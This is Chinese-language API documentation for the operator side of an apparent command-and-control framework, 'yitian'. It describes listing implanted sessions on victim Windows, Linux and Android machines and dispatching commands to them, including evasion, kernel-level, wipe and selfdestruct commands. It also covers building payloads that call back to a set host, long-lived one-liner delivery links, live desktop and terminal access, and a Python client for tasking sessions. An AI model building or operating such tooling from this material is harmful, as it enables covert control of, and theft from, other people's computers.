# 图形界面接入口

给外部图形化分控用的一组接口。和 `/api/*` 那套的区别：这里的字段一旦
定下来就不改，前端可以独立升级；`/api/*` 是跟着内置控制台页面长的，
页面一改接口就动。

## 覆盖范围（边界）

`/api/v2` 只覆盖「只读状态 + 会话 + 命令清单 + 任务 + 构建 + 统计」，
不是 v1 的全量镜像。内置控制台也是两者混用：状态/任务走 v2，运维交互走 v1。

| 能力 | v2 接口 | v1 对应 |
|---|---|---|
| 自述 / 状态 | `GET /api/v2`、`GET /api/v2/state` | — |
| 会话 | `GET /api/v2/sessions[/<id>]`、`DELETE /api/v2/sessions/<id>` | `/api/sessions...` |
| 命令清单 | `GET /api/v2/commands` | `/api/commands` |
| 任务 | `POST /api/v2/task`、`GET /api/v2/tasks[/<id>]` | `/api/task`、`/api/tasks` |
| 构建 | `GET/POST /api/v2/builds`（支持 `reuse_build`） | `/api/builds` |
| 统计 | `GET /api/v2/stats` | `/api/stats` |

以下运维 / 交互能力**仍走 v1**，v2 不提供也不承诺字段稳定：

- 热更新：`POST /api/update`、`GET /api/update/<id>`（免鉴权下载 `/u/<ticket>`）
- 热配置 / 唤醒：`GET/PATCH /api/sessions/<id>/config`、`POST /api/sessions/<id>/wake`
- 环境画像：`GET /api/sessions/<id>/profile`
- PTY 终端：`/api/term/*`
- 分块传输：`/api/xfer/*`
- 实时桌面：`/api/desk/*`
- 拓扑与中继候选：`GET /api/topology`、`GET /api/sessions/<id>/relay_candidates`
- 现构建 / 投递：`/api/bootstrap`、`/api/deliver*`

## 连上之前

服务端地址就是控制台地址。认证只认一个头：

```
Authorization: Bearer <token>
```

token 在服务器 `/root/.yitian/server.json` 的 `api_token` 字段，也可以用
`POST /api/login` 拿（body `{"password": "..."}`，返回 `{"token": "..."}`）。
没有 token 一律 401，跟从哪个页面发出来的请求无关。

跨域默认收紧（1.0.5）：`cors_origins` 为空时不下发任何 `Access-Control-Allow-*`，
只允许同源/同站调用。外部图形化分控（不同 Origin）需要先在服务端
`server.json` 配置白名单，例如：

```json
{"cors_origins": "https://gui.example,http://127.0.0.1:8081"}
```

只有白名单内的 `Origin` 会被回显到 `Access-Control-Allow-Origin`（带
`Vary: Origin`）；设为 `"*"` 才通配（仅建议本地开发）。预检 `OPTIONS` 不需要 token，
照常回 204，但未授权的 Origin 拿不到 CORS 放行头，浏览器会自行拦截。
凭据始终走 `Authorization: Bearer`，不放 Cookie。

管理面单次请求体默认上限 **32MB**（`max_body_mb` 可调）；超限返回
`413 {"error": "...", "error_code": "ERR_BODY_TOO_LARGE", "trace_id": "..."}`。
所有错误响应保留 `error` 字段并附带稳定 `error_code` 与 `trace_id`。

## 先读自述

```
GET /api/v2
```

返回全部端点、参数、返回字段。接入方照这个拼就行，不用读源码。
这个响应是代码生成的，不会和实现不同步。

## 一屏全量

```
GET /api/v2/state
```

```json
{
  "server": "yitian",
  "ts": 1797670000000,
  "sessions": [ ... ],
  "tasks": [ ... ],
  "stats": {"sessions": 3, "alive": 2, "builds": 5, "tasks": 41},
  "ports": {"tcp": 18443, "http": 18080, "api": 5000}
}
```

刚连上只要这一个请求就能把界面画出来。以前要连打三个接口，
任何一个失败页面就是半截的。

## 会话

```
GET    /api/v2/sessions
GET    /api/v2/sessions/<id>
DELETE /api/v2/sessions/<id>
```

单条会话比 v1 多四个字段：

| 字段 | 用途 |
|---|---|
| `host_label` | 直接显示的名字。`域\用户`，没上报就退到 IP，再没有就是「未知主机」 |
| `idle_ms` | 距上次心跳多少毫秒，已经夹到非负。拿去上色，不用自己减时间戳 |
| `can` | 这台机器支持的命令名数组 |
| `host_uid` | 主机身份，32 位十六进制；老载荷没有就是空串 |

`host_uid` 是从机器自身派生的（Windows 取 `MachineGuid` + 用户 SID，
Linux 取 `/etc/machine-id`，Android 取 `ANDROID_ID`）。同一份载荷投到
多台机器上靠它区分会话；同一台机器重连它不变。

两个用处：

- 界面上显示前 8 位，用来分辨「同 NAT 后面的两台机器」
- `wipe` 的确认令牌是 `WIPE-` + 前 8 位，所以这个值必须能读到

老载荷（1.0.0）没有这个字段，值为空串。此时会话按 `build_id`（HTTP 再叠 IP）
区分，同 NAT 多机会互顶——这是已知限制，不是接口 bug。

`can` 是为了让按钮能灰掉。C# 载荷 95 条命令，Python 轨 28 条，Android 24 条，
不分轨的话操作员在 Python 会话上点「内核层」，只会收到一句
「kernel 只有 C# 载荷有」，白点一次。

`DELETE` 只是把会话从列表里摘掉，目标机上的进程还在跑，它下次心跳
会重新注册回来。要真结束得下发 `kill` 或 `selfdestruct`。

## 命令清单

```
GET /api/v2/commands
```

```json
{
  "commands": [
    {"name": "kernel", "tracks": ["cs"], "both": false},
    {"name": "shell",  "tracks": ["cs", "py"], "both": true}
  ],
  "groups": [
    {"id": "evasion", "title": "对抗", "commands": ["evasion", "unhook", "syscall", "kernel", ...]}
  ]
}
```

命令表是从 `YjAgent.cs` 的 switch 和 `agent.py` 的 `_cmd_*` 里现读的，
不是手抄的静态表。加一条命令不用改这里，接口自动反映。

## 下发命令

```
POST /api/v2/task
```

```json
{"session": "a1b2c3", "cmd": "shell", "args": {"cmd": "whoami /all"}, "wait": 30}
```

`wait` 大于 0 时同步等到任务结束，把输出一起带回来：

```json
{"task_id": 42, "session": "a1b2c3", "cmd": "shell",
 "status": 2, "output": "...", "done": true}
```

`wait=0`（默认）立刻返回 `task_id`，前端自己去轮询。

`status` 的取值：`0` 排队、`1` 已下发未回、`2` 成功、`3` 失败。

超时了也回 200，带 `done: false` 和 `error` 说明。**不要**把它当成失败
重发——任务已经出去了，重发会让目标机执行两遍。

二进制参数走 `args.data_b64`，base64 字符串，服务端还原成 bytes 再进队列
（`upload` 这类命令需要）。

## 任务

```
GET /api/v2/tasks?session=<id>&limit=100&output=1
GET /api/v2/tasks/<id>
```

列表默认不带 `output`。任务输出可能是几十 MB 的下载包，带上会让
单次响应膨胀到那个量级。要看正文用单条接口，或者显式 `output=1`。

## 生成载荷

```
POST /api/v2/builds
```

```json
{"lang": "cs", "host": "payload.x5m.pro", "port": 18443, "name": "yj_prod"}
```

`lang` 可选 `cs` / `linux` / `apk`。`host` 不传就用服务端配置里的
`default_payload_host`，不会静默落到 `127.0.0.1`（那样生成出来的载荷
只有本机能连，构建成功、文件也能跑，就是永远不上线）。

返回里有 `download_url` 和 `oneliner`；一行命令为 的 `/b/<token>` 长期链接（不过期、不限次数；目标机每次执行时现构建，成功后服务端删除产物）。

## 环境与载荷体积

```
GET /api/env
```

返回构建页需要的一组环境信息：

```json
{
  "ips": ["192.168.1.10", "127.0.0.1"],
  "host": "teamserver",
  "default_host": "payload.example.com",
  "default_port": 18443,
  "ports": {"tcp": 18443, "http": 18080, "api": 5000},
  "sizes": {
    "cs": {"bytes": 157184, "text": "153.5 KB"},
    "cs_raw": {"bytes": 360448, "text": "352.0 KB"},
    "linux": {"bytes": 79415, "text": "77.6 KB"},
    "apk": {"bytes": 37260, "text": "36.4 KB"}
  }
}
```

- `ports` 与 `default_port` 是服务端实际监听值，生成载荷时拿它们校验端口，
  不要手填。
- `sizes`（1.0.1 新增）来自 `common.sizes` 在每次构建成功时写入的
  `sizes.json`，键含义：`cs` 加壳后的 C# exe、`cs_raw` 裸编译 exe、
  `linux` 单文件 `.py`、`apk` APK。每项是上一次真正构建成功的实测体积。
  没构建过的形态不会出现在对象里，界面应显示「未构建」而不是编一个数字。

## 实时事件

WebSocket，和内置控制台共用同一条通道：

```
ws://<host>/ws?token=<token>
```

消息格式 `{"kind": "...", "data": {...}}`，`kind` 取值：

| kind | 什么时候 |
|---|---|
| `hello` | 刚连上，`data.server` 是服务名 |
| `session_new` | 新会话上线 |
| `session_lost` | 会话掉线 |
| `session_update` | 会话信息变了（重注册、sleep 调整） |
| `task_new` | 任务下发 |
| `task_output` | 任务有增量输出 |
| `task_done` | 任务结束 |

服务端不会因为某个客户端卡住就停掉广播：写之前先 select 探可写性，
不可写直接踢掉那条连接，其余客户端照常收。所以前端断线要自己重连。

## 时间戳

全部是**毫秒**，包括 `ts` / `first_seen` / `last_seen` / `idle_ms`。

## 一个最小的 Python 客户端

```python
import json, urllib.request

BASE = "http://127.0.0.1:5000"
TOK = "把 token 填这里"

def call(path, method="GET", body=None):
    data = json.dumps(body).encode() if body else None
    req = urllib.request.Request(
        BASE + path, data=data, method=method,
        headers={"Authorization": "Bearer " + TOK,
                 "Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read())

st = call("/api/v2/state")
print("在线 %d / 总共 %d" % (st["stats"]["alive"], st["stats"]["sessions"]))

for s in st["sessions"]:
    print(s["host_label"], s["transport"], "支持 %d 条命令" % len(s["can"]))

# 同步跑一条命令，最多等 30 秒
r = call("/api/v2/task", "POST",
         {"session": st["sessions"][0]["id"], "cmd": "sysinfo", "wait": 30})
print(r["output"])
```
